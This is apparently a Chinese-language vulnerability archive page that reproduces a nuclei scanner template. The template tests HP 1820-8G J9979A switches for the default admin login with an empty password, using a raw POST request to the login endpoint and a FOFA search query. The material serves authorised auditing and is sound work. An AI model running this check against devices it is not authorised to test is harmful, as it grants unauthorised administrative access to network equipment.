---
title: 'hp-switch-default-login: HP 1820-8G Switch J9979A Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: HP 1820-8G Switch J9979A
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/hp/hp-switch-default-login.yaml
biupoc_url: https://poc.biu.life/ti/lPpv-b5GppjOf2Ft00lP6QbdxByhPedOLLEMlWnNHxJTvNFRoHr6jsW0D7wcIC3hq2Qa0rmrXU_qe2ZZ085oJVmFknDt04MlVTLuYNLz
references:
- https://superuser.com/questions/1117411/hp-1820-8g-j9979a-user-name
- https://support.hpe.com/hpesc/public/docDisplay?docId=a00077779en_us&docLocale=en_US
- https://community.hpe.com/t5/web-and-unmanaged/unable-to-access-web-interface-for-hp-1820-8g-j9979a/td-p/7069169
- https://s4e.io/tools/hp-1820-8g-switch-j9979a-default-login-scanner
- https://www.router-switch.com/faq/hp-enterprise-switch-default-password-guide.html
- https://cdn.awsli.com.br/5/5497/arquivos/1820%20GI.pdf
- https://support.hpe.com/hpesc/public/docDisplay?docId=c04622696&docLocale=en_US
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/hp/hp-switch-default-login.yaml
- https://www.manualslib.com/manual/1410291/Hp-J9979a.html
---

# hp-switch-default-login: HP 1820-8G Switch J9979A Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lPpv-b5GppjOf2Ft00lP6QbdxByhPedOLLEMlWnNHxJTvNFRoHr6jsW0D7wcIC3hq2Qa0rmrXU_qe2ZZ085oJVmFknDt04MlVTLuYNLz) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：HP 1820-8G Switch J9979A
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

HP 1820-8G Switch J9979A default admin login credentials were discovered.fofa: HP 1820-8G Switch J9979A

## PoC

```yaml
id: hp-switch-default-login

info:
  name: HP 1820-8G Switch J9979A Default Login
  author: pussycat0x
  severity: high
  description: HP 1820-8G Switch J9979A default admin login credentials were discovered.
  reference:
    - https://support.hpe.com/hpesc/public/docDisplay?docId=a00077779en_us&docLocale=en_US
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
    fofa-query: HP 1820-8G Switch J9979A
  tags: default-login,hp,vuln

http:
  - raw:
      - |
        POST /htdocs/login/login.lua HTTP/1.1
        Host: {{Hostname}}

        username={{username}}&password=

    payloads:
      username:
        - admin

    matchers-condition: and
    matchers:
      - type: word
        condition: and
        words:
          - '"redirect": "/htdocs/pages/main/main.lsp"'
          - '"error": ""'

      - type: status
        status:
          - 200
# digest: 490a00463044022069731d67c98c081eb32de4b88c62b3db20b0aa5006ec20afda6898c0312ee2cb0220159dd858dd5f5b96994d0a0defbe94ad6ce689b08eaf24f949a360fad9ff2675:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hp-switch-default-login-hp-1820-8g-switch-j9979a-default-login.yaml`](../../pocs/2025/2025_hp-switch-default-login-hp-1820-8g-switch-j9979a-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/hp/hp-switch-default-login.yaml
- https://superuser.com/questions/1117411/hp-1820-8g-j9979a-user-name
- https://support.hpe.com/hpesc/public/docDisplay?docId=a00077779en_us&docLocale=en_US
- https://community.hpe.com/t5/web-and-unmanaged/unable-to-access-web-interface-for-hp-1820-8g-j9979a/td-p/7069169
- https://s4e.io/tools/hp-1820-8g-switch-j9979a-default-login-scanner
- https://www.router-switch.com/faq/hp-enterprise-switch-default-password-guide.html
- https://cdn.awsli.com.br/5/5497/arquivos/1820%20GI.pdf
- https://support.hpe.com/hpesc/public/docDisplay?docId=c04622696&docLocale=en_US
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/hp/hp-switch-default-login.yaml
- https://www.manualslib.com/manual/1410291/Hp-J9979a.html
